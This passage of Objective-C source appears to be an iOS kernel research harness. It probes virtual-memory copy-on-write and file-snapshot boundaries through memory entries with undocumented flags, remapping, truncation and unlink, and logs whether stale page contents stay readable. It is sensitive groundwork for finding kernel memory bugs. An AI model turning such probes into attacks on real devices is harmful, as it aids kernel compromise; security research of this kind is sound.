             pSetKr, (unsigned)riUnl.pages_resident, (unsigned)(uint8_t)mcUnl, mlNvKr, mlNvOld, mlUnlB9,
             dnPurgeKr, dnBehKr, (unsigned)riDn.pages_resident, (unsigned)(uint8_t)mcPostDn, dnSurfB9,
             zwMl, zwEmp, zwBeh, zwPreSh, zwPostSh, (unsigned)riZw.pages_resident, (unsigned)(uint8_t)mcZwPost, zwNv, zwSurfB10, subKr, subShKr, subCpKr];
            [report appendFormat:@"  mapPurgDetail: make=0x%x map=0x%x(sm=%u,ref=%u,res=%u,pget=0x%x:%d,pset=0x%x:%d,pvol=0x%x:%d,b9=0x%02x) shPurg=(0x%x,map=0x%x,sm=%u,ref=%u,get=0x%x:%d,vol=0x%x:%d) koPurg=(0x%x,map=0x%x,get=0x%x:%d) anonPurg=(0x%x,set=0x%x,remap=0x%x,rget=0x%x:%d) | anonPurgChain: cow=(0x%x,get=0x%x:%d,b11=0x%02x->0x%02x) sh=(make=0x%x,map=0x%x,get=0x%x:%d,set=0x%x,post=0x%x:%d) namedCreate=(make=0x%x,map=0x%x,get=0x%x:%d,set=0x%x,re=0x%x,mc=0x%x->0x%x,res=%u) namedZwp=(mk=0x%x,sh=0x%x/0x%x,ml=%d,emp=0x%x,zwp=0x%x,mc=0x%x,b0=0x%02x,shB0=0x%02x,shGet=0x%x:%d,nv=0x%x)\n",
             pMemKr, pMapKr, (unsigned)riPMap.share_mode, (unsigned)riPMap.ref_count, (unsigned)riPMap.pages_resident,
             pMapGetKr, pMapState, pMapSetKr, pMapSetState, pMapVolKr, pMapSetVol, pMapB9,
             pShKr, pShMapKr, (unsigned)riPSh.share_mode, (unsigned)riPSh.ref_count, pShGetKr, pShSt, pShVolKr, pShVol,
             pKoKr, pKoMapKr, pKoGetKr, pKoSt,
             apKr, apCtrlKr, apRemapKr, apRemapGetKr, apRemapState,
             apCowKr, apCowGetPreKr, apCowGetPre, apCowB11Pre, apCowB11Post,
             apShMakeKr, apShMapKr, apShGetKr, apShGet, apShSetKr, apShPostKr, apShPost,
             ncKr, ncMapKr, ncGetKr, ncGet, ncSetKr, ncReKr, (unsigned)(uint8_t)ncMcPre, (unsigned)(uint8_t)ncMcPost, (unsigned)ncResPost,
             nczKr, nczShMake, nczShMap, nczMl, nczEmpKr, nczZwpKr, (unsigned)(uint8_t)nczMcPost, nczB0Post, nczShB0, nczShGetKr, nczShSt, nczNvKr];
        }

        if (shRemapCow) vm_deallocate(mach_task_self(), shRemapCow, 16384);
        if (cpRwTrue) vm_deallocate(mach_task_self(), cpRwTrue, 16384);
        if (cpRwFalse) vm_deallocate(mach_task_self(), cpRwFalse, 16384);
        if (cpRwEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), cpRwEntry);
        if (srRemap) vm_deallocate(mach_task_self(), srRemap, 16384);
        if (shAddr) vm_deallocate(mach_task_self(), shAddr, 16384);
        if (shEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), shEntry);
        if (cpCowAddr) vm_deallocate(mach_task_self(), cpCowAddr, 16384);
        if (cpRoAddr) vm_deallocate(mach_task_self(), cpRoAddr, 16384);
        if (cpMappedFalse) vm_deallocate(mach_task_self(), cpMappedFalse, 16384);

        if (extRemap) vm_deallocate(mach_task_self(), extRemap, 16384);
        if (rwMappedCow) vm_deallocate(mach_task_self(), rwMappedCow, 16384);
        if (rwEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rwEntry);
        if (cpEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), cpEntry);
        if (mappedCow) vm_deallocate(mach_task_self(), mappedCow, 16384);
        if (memEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), memEntry);
        CFRelease(surf);

        // Multi-page (64 KiB) IOSurface + MAP_MEM_VM_SHARE + partial-page VM_BEHAVIOR_DONTNEED/CAN_REUSE boundary check
        NSDictionary *mpProps = @{
            (__bridge NSString *)kIOSurfaceWidth: @128,
            (__bridge NSString *)kIOSurfaceHeight: @128,
            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
            (__bridge NSString *)kIOSurfaceAllocSize: @(65536)
        };
        IOSurfaceRef mpSurf = IOSurfaceCreate((__bridge CFDictionaryRef)mpProps);
        if (mpSurf) {
            void *mpBase = IOSurfaceGetBaseAddress(mpSurf);
            if (mpBase) {
                ((volatile uint8_t *)mpBase)[0] = 0x11;
                ((volatile uint8_t *)mpBase)[16384] = 0x22;
                ((volatile uint8_t *)mpBase)[32768] = 0x33;
                ((volatile uint8_t *)mpBase)[49152] = 0x44;
            }
            memory_object_size_t mpShSz = 65536;
            mach_port_t mpShEntry = MACH_PORT_NULL;
            kern_return_t mpMk = makeEntryFn(mach_task_self(), &mpShSz, (memory_object_offset_t)(uintptr_t)mpBase,
                                             VM_PROT_READ | VM_PROT_WRITE | 0x400000, &mpShEntry, MACH_PORT_NULL);
            vm_address_t mpShAddr = 0;
            kern_return_t mpMap = (mpShEntry != MACH_PORT_NULL) ?
                vmMapFn(mach_task_self(), &mpShAddr, 65536, 0, VM_FLAGS_ANYWHERE, mpShEntry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
            kern_return_t mpDn = (mpMap == KERN_SUCCESS && mpShAddr) ?
                vm_behavior_set(mach_task_self(), mpShAddr + 16384, 16384, VM_BEHAVIOR_DONTNEED) : KERN_INVALID_ARGUMENT;
            kern_return_t mpCan = (mpMap == KERN_SUCCESS && mpShAddr) ?
                vm_behavior_set(mach_task_self(), mpShAddr + 32768, 16384, VM_BEHAVIOR_CAN_REUSE) : KERN_INVALID_ARGUMENT;
            uint8_t mcVec[4] = {0xff, 0xff, 0xff, 0xff};
            typedef int (*KPMincoreFn2)(const void *, size_t, char *);
            KPMincoreFn2 mcFn2 = (KPMincoreFn2)dlsym(RTLD_DEFAULT, "mincore");
            if (mcFn2 && mpMap == KERN_SUCCESS && mpShAddr) mcFn2((const void *)mpShAddr, 65536, (char *)mcVec);
            uint8_t p0 = (mpMap == KERN_SUCCESS && mpShAddr) ? ((volatile uint8_t *)mpShAddr)[0] : 0;
            uint8_t p1 = (mpMap == KERN_SUCCESS && mpShAddr) ? ((volatile uint8_t *)mpShAddr)[16384] : 0;
            uint8_t p2 = (mpMap == KERN_SUCCESS && mpShAddr) ? ((volatile uint8_t *)mpShAddr)[32768] : 0;
            uint8_t p3 = (mpMap == KERN_SUCCESS && mpShAddr) ? ((volatile uint8_t *)mpShAddr)[49152] : 0;
            [report appendFormat:@"  multiPage64k: mk=0x%x map=0x%x dn=0x%x can=0x%x mc=[%02x,%02x,%02x,%02x] bytes=[%02x,%02x,%02x,%02x]\n",
             mpMk, mpMap, mpDn, mpCan, mcVec[0], mcVec[1], mcVec[2], mcVec[3], p0, p1, p2, p3];
            if (mpShAddr) vm_deallocate(mach_task_self(), mpShAddr, 65536);
            if (mpShEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mpShEntry);
            CFRelease(mpSurf);
        }
    } else {
        if (surf) CFRelease(surf);
        [report appendFormat:@"  external-object CoW probe skipped (surf=%p makeEntry=%p vmMap=%p)\n",
         (const void *)surf, (const void *)makeEntryFn, (const void *)vmMapFn];
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase2c_snap"];
    [report appendString:@"\n--- Phase 2C: File-Copy Snapshot Boundary (27.3b2 vmo_snapshot_policy) ---\n"];
    {
        NSString *snapPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_%d.bin", getpid()]];
        int sfd = open(snapPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
        if (sfd >= 0) {
            size_t ps = pagesize ? (size_t)pagesize : 16384;
            void *buf0 = malloc(ps);
            void *buf1 = malloc(ps);
            if (buf0 && buf1) {
                memset(buf0, 0xA1, ps);
                memset(buf1, 0xB2, ps);
                ssize_t w0 = write(sfd, buf0, ps);
                ssize_t w1 = write(sfd, buf1, ps);
                void *privMap = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, sfd, 0);
                void *shMap = mmap(NULL, ps * 2, PROT_READ, MAP_SHARED, sfd, 0);
                uint8_t touch0 = (privMap != MAP_FAILED) ? ((volatile uint8_t *)privMap)[0] : 0;

                vm_address_t remapCopy = 0;
                vm_prot_t rCur = 0, rMax = 0;
                kern_return_t rKr = (privMap != MAP_FAILED) ?
                    vm_remap(mach_task_self(), &remapCopy, ps * 2, 0, VM_FLAGS_ANYWHERE,
                             mach_task_self(), (vm_address_t)privMap, TRUE, &rCur, &rMax, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;

                mach_port_t snapEntry = MACH_PORT_NULL;
                memory_object_size_t seSz = ps * 2;
                kern_return_t seMk = (makeEntryFn && privMap != MAP_FAILED) ?
                    makeEntryFn(mach_task_self(), &seSz, (memory_object_offset_t)(uintptr_t)privMap,
                                VM_PROT_READ | 0x400000, &snapEntry, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                vm_address_t seAddr = 0;
                kern_return_t seMap = (vmMapFn && snapEntry != MACH_PORT_NULL) ?
                    vmMapFn(mach_task_self(), &seAddr, ps * 2, 0, VM_FLAGS_ANYWHERE, snapEntry, 0, TRUE,
                            VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;

                int truncRc = ftruncate(sfd, (off_t)ps);
                struct stat sst = {0};
                int fstatRc = fstat(sfd, &sst);

                typedef int (*KPMincoreFn3)(const void *, size_t, char *);
                KPMincoreFn3 mcFn3 = (KPMincoreFn3)dlsym(RTLD_DEFAULT, "mincore");
                uint8_t mcPriv[2] = {0xff, 0xff}, mcRemap[2] = {0xff, 0xff}, mcEnt[2] = {0xff, 0xff};
                if (mcFn3 && privMap != MAP_FAILED) mcFn3(privMap, ps * 2, (char *)mcPriv);
                if (mcFn3 && rKr == KERN_SUCCESS && remapCopy) mcFn3((const void *)remapCopy, ps * 2, (char *)mcRemap);
                if (mcFn3 && seMap == KERN_SUCCESS && seAddr) mcFn3((const void *)seAddr, ps * 2, (char *)mcEnt);

                uint8_t outBytePriv = 0, outByteSh = 0, outByteRemap = 0, outByteEnt = 0;
                vm_size_t gotSz = 0;
                kern_return_t rdPriv = (privMap != MAP_FAILED) ?
                    vm_read_overwrite(mach_task_self(), (vm_address_t)privMap + ps, 1, (vm_address_t)&outBytePriv, &gotSz) : KERN_INVALID_ARGUMENT;
                kern_return_t rdSh = (shMap != MAP_FAILED) ?
                    vm_read_overwrite(mach_task_self(), (vm_address_t)shMap + ps, 1, (vm_address_t)&outByteSh, &gotSz) : KERN_INVALID_ARGUMENT;
                kern_return_t rdRemap = (rKr == KERN_SUCCESS && remapCopy) ?
                    vm_read_overwrite(mach_task_self(), remapCopy + ps, 1, (vm_address_t)&outByteRemap, &gotSz) : KERN_INVALID_ARGUMENT;
                kern_return_t rdEnt = (seMap == KERN_SUCCESS && seAddr) ?
                    vm_read_overwrite(mach_task_self(), seAddr + ps, 1, (vm_address_t)&outByteEnt, &gotSz) : KERN_INVALID_ARGUMENT;

                [report appendFormat:@"  fileSnap(w=%zd/%zd,t0=0x%02x,trunc=%d,sz=%lld/%d): priv=(rd=0x%x:0x%02x,mc=%02x,%02x) sh=(rd=0x%x:0x%02x) remap=(mk=0x%x,rd=0x%x:0x%02x,mc=%02x,%02x) entryCopy=(mk=0x%x,map=0x%x,rd=0x%x:0x%02x,mc=%02x,%02x)\n",
                 w0, w1, touch0, truncRc, (long long)sst.st_size, fstatRc,
                 rdPriv, outBytePriv, mcPriv[0], mcPriv[1],
                 rdSh, outByteSh,
                 rKr, rdRemap, outByteRemap, mcRemap[0], mcRemap[1],
                 seMk, seMap, rdEnt, outByteEnt, mcEnt[0], mcEnt[1]];

                // Phase 2C.2: MAP_MEM_VM_COPY (0x200000) + RW MAP_PRIVATE + ftruncate(0) copy-fault boundary
                mach_port_t vmCopyEnt = MACH_PORT_NULL;
                memory_object_size_t vmCopySz = ps * 2;
                kern_return_t vmCopyMk = (makeEntryFn && privMap != MAP_FAILED) ?
                    makeEntryFn(mach_task_self(), &vmCopySz, (memory_object_offset_t)(uintptr_t)privMap,
                                VM_PROT_READ | 0x200000 /* MAP_MEM_VM_COPY */, &vmCopyEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                vm_address_t vmCopyAddrF = 0, vmCopyAddrT = 0;
                kern_return_t vmCopyMapF = (vmMapFn && vmCopyEnt != MACH_PORT_NULL) ?
                    vmMapFn(mach_task_self(), &vmCopyAddrF, ps * 2, 0, VM_FLAGS_ANYWHERE, vmCopyEnt, 0, FALSE,
                            VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                kern_return_t vmCopyMapT = (vmMapFn && vmCopyEnt != MACH_PORT_NULL) ?
                    vmMapFn(mach_task_self(), &vmCopyAddrT, ps * 2, 0, VM_FLAGS_ANYWHERE, vmCopyEnt, 0, TRUE,
                            VM_PROT_READ, VM_PROT_READ, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                int trunc0Rc = ftruncate(sfd, 0);
                uint8_t vcByteF = 0, vcByteT = 0, remAfter0 = 0;
                kern_return_t vcRdF = (vmCopyMapF == KERN_SUCCESS && vmCopyAddrF) ?
                    vm_read_overwrite(mach_task_self(), vmCopyAddrF + ps, 1, (vm_address_t)&vcByteF, &gotSz) : KERN_INVALID_ARGUMENT;
                kern_return_t vcRdT = (vmCopyMapT == KERN_SUCCESS && vmCopyAddrT) ?
                    vm_read_overwrite(mach_task_self(), vmCopyAddrT + ps, 1, (vm_address_t)&vcByteT, &gotSz) : KERN_INVALID_ARGUMENT;
                kern_return_t remRd0 = (rKr == KERN_SUCCESS && remapCopy) ?
                    vm_read_overwrite(mach_task_self(), remapCopy + ps, 1, (vm_address_t)&remAfter0, &gotSz) : KERN_INVALID_ARGUMENT;
                [report appendFormat:@"  fileSnapVmCopy(trunc0=%d): mk=0x%x mapF=(0x%x,rd=0x%x:0x%02x) mapT=(0x%x,rd=0x%x:0x%02x) rem0=(rd=0x%x:0x%02x)\n",
                 trunc0Rc, vmCopyMk, vmCopyMapF, vcRdF, vcByteF, vmCopyMapT, vcRdT, vcByteT, remRd0, remAfter0];
                if (vmCopyAddrT) vm_deallocate(mach_task_self(), vmCopyAddrT, ps * 2);
                if (vmCopyAddrF) vm_deallocate(mach_task_self(), vmCopyAddrF, ps * 2);
                if (vmCopyEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), vmCopyEnt);

                // Phase 2C.3: F_NOCACHE + reopened O_RDONLY + pre/post ftruncate(0) fault boundary
                NSString *snapPath2 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_nc_%d.bin", getpid()]];
                int wfd2 = open(snapPath2.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd2 >= 0) {
                    fcntl(wfd2, F_NOCACHE, 1);
                    ssize_t nw0 = write(wfd2, buf0, ps);
                    ssize_t nw1 = write(wfd2, buf1, ps);
                    fsync(wfd2);
                    close(wfd2);
                    int rfd2 = open(snapPath2.fileSystemRepresentation, O_RDONLY);
                    int tfd2 = open(snapPath2.fileSystemRepresentation, O_RDWR);
                    if (rfd2 >= 0 && tfd2 >= 0 && nw0 == (ssize_t)ps && nw1 == (ssize_t)ps) {
                        fcntl(rfd2, F_NOCACHE, 1);
                        void *ncPriv = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rfd2, 0);
                        uint8_t ncMcPre[2] = {0xff, 0xff};
                        if (mcFn3 && ncPriv != MAP_FAILED) mcFn3(ncPriv, ps * 2, (char *)ncMcPre);
                        vm_address_t ncRemPre = 0;
                        vm_prot_t ncCur = 0, ncMax = 0;
                        kern_return_t ncRemPreKr = (ncPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &ncRemPre, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)ncPriv, TRUE, &ncCur, &ncMax, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                        int ncTruncRc = ftruncate(tfd2, 0);
                        uint8_t ncMcPost[2] = {0xff, 0xff};
                        if (mcFn3 && ncPriv != MAP_FAILED) mcFn3(ncPriv, ps * 2, (char *)ncMcPost);
                        vm_address_t ncRemPost = 0;
                        vm_prot_t ncCur2 = 0, ncMax2 = 0;
                        kern_return_t ncRemPostKr = (ncPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &ncRemPost, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)ncPriv, TRUE, &ncCur2, &ncMax2, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                        uint8_t bPriv1 = 0, bRemPre1 = 0, bRemPost1 = 0;
                        kern_return_t rdNcPriv = (ncPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)ncPriv + ps, 1, (vm_address_t)&bPriv1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t rdNcPre = (ncRemPreKr == KERN_SUCCESS && ncRemPre) ?
                            vm_read_overwrite(mach_task_self(), ncRemPre + ps, 1, (vm_address_t)&bRemPre1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t rdNcPost = (ncRemPostKr == KERN_SUCCESS && ncRemPost) ?
                            vm_read_overwrite(mach_task_self(), ncRemPost + ps, 1, (vm_address_t)&bRemPost1, &gotSz) : KERN_INVALID_ARGUMENT;
                        [report appendFormat:@"  fileSnapNoCache(trunc0=%d,mcPre=%02x,%02x,mcPost=%02x,%02x): priv=(0x%x:0x%02x) remPre=(0x%x,rd=0x%x:0x%02x) remPost=(0x%x,rd=0x%x:0x%02x)\n",
                         ncTruncRc, ncMcPre[0], ncMcPre[1], ncMcPost[0], ncMcPost[1],
                         rdNcPriv, bPriv1, ncRemPreKr, rdNcPre, bRemPre1, ncRemPostKr, rdNcPost, bRemPost1];
                        if (ncRemPost) vm_deallocate(mach_task_self(), ncRemPost, ps * 2);
                        if (ncRemPre) vm_deallocate(mach_task_self(), ncRemPre, ps * 2);
                        if (ncPriv != MAP_FAILED) munmap(ncPriv, ps * 2);
                    }
                    if (rfd2 >= 0) close(rfd2);
                    if (tfd2 >= 0) close(tfd2);
                    unlink(snapPath2.fileSystemRepresentation);
                }

                // Phase 2C.4: Pure lazy fault beyond EOF (ftruncate(0) before any vm_remap or touch)
                [KPLog.shared setBreadcrumb:@"kernel:phase2c4_lazy"];
                [KPLog.shared append:@"[kernel.mitigations] Phase 2C.4 fileSnapPureLazy start"];
                NSString *snapPath3 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_lazy_%d.bin", getpid()]];
                int wfd3 = open(snapPath3.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd3 >= 0) {
                    fcntl(wfd3, F_NOCACHE, 1);
                    ssize_t lw0 = write(wfd3, buf0, ps);
                    ssize_t lw1 = write(wfd3, buf1, ps);
                    fsync(wfd3);
                    close(wfd3);
                    int rfd3 = open(snapPath3.fileSystemRepresentation, O_RDONLY);
                    int tfd3 = open(snapPath3.fileSystemRepresentation, O_RDWR);
                    if (rfd3 >= 0 && tfd3 >= 0 && lw0 == (ssize_t)ps && lw1 == (ssize_t)ps) {
                        fcntl(rfd3, F_NOCACHE, 1);
                        void *lzPriv = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rfd3, 0);
                        void *lzSh = mmap(NULL, ps * 2, PROT_READ, MAP_SHARED, rfd3, 0);
                        uint8_t lzMc0[2] = {0xff, 0xff}, lzMc1[2] = {0xff, 0xff}, lzMc2[2] = {0xff, 0xff};
                        if (mcFn3 && lzPriv != MAP_FAILED) mcFn3(lzPriv, ps * 2, (char *)lzMc0);
                        int lzTruncRc = ftruncate(tfd3, 0);
                        if (mcFn3 && lzPriv != MAP_FAILED) mcFn3(lzPriv, ps * 2, (char *)lzMc1);
                        uint8_t bLzPriv = 0, bLzSh = 0, bLzRem = 0;
                        kern_return_t rdLzPriv = (lzPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)lzPriv + ps, 1, (vm_address_t)&bLzPriv, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t rdLzSh = (lzSh != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)lzSh + ps, 1, (vm_address_t)&bLzSh, &gotSz) : KERN_INVALID_ARGUMENT;
                        if (mcFn3 && lzPriv != MAP_FAILED) mcFn3(lzPriv, ps * 2, (char *)lzMc2);
                        vm_address_t lzRem = 0;
                        vm_prot_t lzCur = 0, lzMax = 0;
                        kern_return_t lzRemKr = (lzPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &lzRem, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)lzPriv, TRUE, &lzCur, &lzMax, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                        kern_return_t rdLzRem = (lzRemKr == KERN_SUCCESS && lzRem) ?
                            vm_read_overwrite(mach_task_self(), lzRem + ps, 1, (vm_address_t)&bLzRem, &gotSz) : KERN_INVALID_ARGUMENT;
                        [report appendFormat:@"  fileSnapPureLazy(trunc0=%d,mc=%02x,%02x->%02x,%02x->%02x,%02x): priv=(0x%x:0x%02x) sh=(0x%x:0x%02x) postRem=(0x%x,rd=0x%x:0x%02x)\n",
                         lzTruncRc, lzMc0[0], lzMc0[1], lzMc1[0], lzMc1[1], lzMc2[0], lzMc2[1],
                         rdLzPriv, bLzPriv, rdLzSh, bLzSh, lzRemKr, rdLzRem, bLzRem];
                        if (lzRem) vm_deallocate(mach_task_self(), lzRem, ps * 2);
                        if (lzSh != MAP_FAILED) munmap(lzSh, ps * 2);
                        if (lzPriv != MAP_FAILED) munmap(lzPriv, ps * 2);
                    }
                    if (rfd3 >= 0) close(rfd3);
                    if (tfd3 >= 0) close(tfd3);
                    unlink(snapPath3.fileSystemRepresentation);
                }

                // Phase 2C.5a: Isolated RW MAP_PRIVATE (no MAP_SHARED) + ftruncate(0) + vm_write CoW + unlink + block reuse
                [KPLog.shared setBreadcrumb:@"kernel:phase2c5_wu"];
                [KPLog.shared append:@"[kernel.mitigations] Phase 2C.5 fileSnapWriteUnlink start"];
                NSString *snapPath4 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_wu_%d.bin", getpid()]];
                int wfd4 = open(snapPath4.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd4 >= 0) {
                    fcntl(wfd4, F_NOCACHE, 1);
                    ssize_t wu0 = write(wfd4, buf0, ps);
                    ssize_t wu1 = write(wfd4, buf1, ps);
                    fsync(wfd4);
                    close(wfd4);
                    int rfd4 = open(snapPath4.fileSystemRepresentation, O_RDONLY);
                    int tfd4 = open(snapPath4.fileSystemRepresentation, O_RDWR);
                    if (rfd4 >= 0 && tfd4 >= 0 && wu0 == (ssize_t)ps && wu1 == (ssize_t)ps) {
                        fcntl(rfd4, F_NOCACHE, 1);
                        void *wuPriv = mmap(NULL, ps * 2, PROT_READ | PROT_WRITE, MAP_PRIVATE, rfd4, 0);
                        uint8_t wuMc0[2] = {0xff, 0xff}, wuMc1[2] = {0xff, 0xff}, wuMc2[2] = {0xff, 0xff};
                        if (mcFn3 && wuPriv != MAP_FAILED) mcFn3(wuPriv, ps * 2, (char *)wuMc0);
                        int wuTrunc = ftruncate(tfd4, 0);
                        if (mcFn3 && wuPriv != MAP_FAILED) mcFn3(wuPriv, ps * 2, (char *)wuMc1);
                        uint8_t wuPreB1 = 0, wuPostWrB1 = 0, wuPostUnlB1 = 0, wuRemB1 = 0;
                        kern_return_t wuRdPre = (wuPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)wuPriv + ps, 1, (vm_address_t)&wuPreB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        uint8_t wrVal = 0xCC;
                        kern_return_t wuWr = (wuPriv != MAP_FAILED) ?
                            vm_write(mach_task_self(), (vm_address_t)wuPriv + ps, (vm_offset_t)&wrVal, 1) : KERN_INVALID_ARGUMENT;
                        kern_return_t wuRdWr = (wuPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)wuPriv + ps, 1, (vm_address_t)&wuPostWrB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        if (mcFn3 && wuPriv != MAP_FAILED) mcFn3(wuPriv, ps * 2, (char *)wuMc2);
                        vm_address_t wuRem = 0; vm_prot_t wuCur = 0, wuMax = 0;
                        kern_return_t wuRemKr = (wuPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &wuRem, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)wuPriv, TRUE, &wuCur, &wuMax, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                        close(rfd4); rfd4 = -1;
                        close(tfd4); tfd4 = -1;
                        int unlRc = unlink(snapPath4.fileSystemRepresentation);
                        NSString *fillPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_fill_%d.bin", getpid()]];
                        int ffd = open(fillPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                        if (ffd >= 0) {
                            fcntl(ffd, F_NOCACHE, 1);
                            void *fillBuf = malloc(ps * 2);
                            if (fillBuf) {
                                memset(fillBuf, 0xEE, ps * 2);
                                write(ffd, fillBuf, ps * 2);
                                fsync(ffd);
                                free(fillBuf);
                            }
                            close(ffd);
                        }
                        kern_return_t wuRdUnl = (wuPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)wuPriv + ps, 1, (vm_address_t)&wuPostUnlB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t wuRdRem = (wuRemKr == KERN_SUCCESS && wuRem) ?
                            vm_read_overwrite(mach_task_self(), wuRem + ps, 1, (vm_address_t)&wuRemB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        [report appendFormat:@"  fileSnapWriteUnlink(trunc0=%d,unl=%d,mc=%02x,%02x->%02x,%02x->%02x,%02x): pre=(0x%x:0x%02x) wr=0x%x(0x%x:0x%02x) postUnl=(0x%x:0x%02x) rem=(0x%x,0x%x:0x%02x)\n",
                         wuTrunc, unlRc, wuMc0[0], wuMc0[1], wuMc1[0], wuMc1[1], wuMc2[0], wuMc2[1],
                         wuRdPre, wuPreB1, wuWr, wuRdWr, wuPostWrB1, wuRdUnl, wuPostUnlB1, wuRemKr, wuRdRem, wuRemB1];
                        unlink(fillPath.fileSystemRepresentation);
                        if (wuRem) vm_deallocate(mach_task_self(), wuRem, ps * 2);
                        if (wuPriv != MAP_FAILED) munmap(wuPriv, ps * 2);
                    }
                    if (rfd4 >= 0) close(rfd4);
                    if (tfd4 >= 0) close(tfd4);
                    unlink(snapPath4.fileSystemRepresentation);
                }

                // Phase 2C.5b: 4-page (64 KiB) F_NOCACHE MAP_PRIVATE + ftruncate(ps) + MAP_MEM_VM_SHARE vs MAP_MEM_VM_COPY
                NSString *snapPath5 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_4p_%d.bin", getpid()]];
                int wfd5 = open(snapPath5.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd5 >= 0) {
                    fcntl(wfd5, F_NOCACHE, 1);
                    void *p4Buf = malloc(ps * 4);
                    ssize_t w4 = -1;
                    if (p4Buf) {
                        memset((uint8_t *)p4Buf + ps * 0, 0x11, ps);
                        memset((uint8_t *)p4Buf + ps * 1, 0x22, ps);
                        memset((uint8_t *)p4Buf + ps * 2, 0x33, ps);
                        memset((uint8_t *)p4Buf + ps * 3, 0x44, ps);
                        w4 = write(wfd5, p4Buf, ps * 4);
                        fsync(wfd5);
                        free(p4Buf);
                    }
                    close(wfd5);
                    int rfd5 = open(snapPath5.fileSystemRepresentation, O_RDONLY);
                    int tfd5 = open(snapPath5.fileSystemRepresentation, O_RDWR);
                    if (rfd5 >= 0 && tfd5 >= 0 && w4 == (ssize_t)(ps * 4)) {
                        fcntl(rfd5, F_NOCACHE, 1);
                        void *p4Priv = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, rfd5, 0);
                        uint8_t p4McPre[4] = {0xff, 0xff, 0xff, 0xff}, p4McPost[4] = {0xff, 0xff, 0xff, 0xff};
                        if (mcFn3 && p4Priv != MAP_FAILED) mcFn3(p4Priv, ps * 4, (char *)p4McPre);
                        int p4Trunc = ftruncate(tfd5, (off_t)ps);
                        if (mcFn3 && p4Priv != MAP_FAILED) mcFn3(p4Priv, ps * 4, (char *)p4McPost);
                        uint8_t b4[4] = {0}; kern_return_t kr4[4] = {0};
                        for (int pi = 0; pi < 4; pi++) {
                            kr4[pi] = (p4Priv != MAP_FAILED) ?
                                vm_read_overwrite(mach_task_self(), (vm_address_t)p4Priv + ps * (size_t)pi, 1, (vm_address_t)&b4[pi], &gotSz) : KERN_INVALID_ARGUMENT;
                        }
                        mach_port_t p4ShEnt = MACH_PORT_NULL, p4CpEnt = MACH_PORT_NULL;
                        memory_object_size_t p4ShSz = ps * 4, p4CpSz = ps * 4;
                        kern_return_t p4ShMk = (makeEntryFn && p4Priv != MAP_FAILED) ?
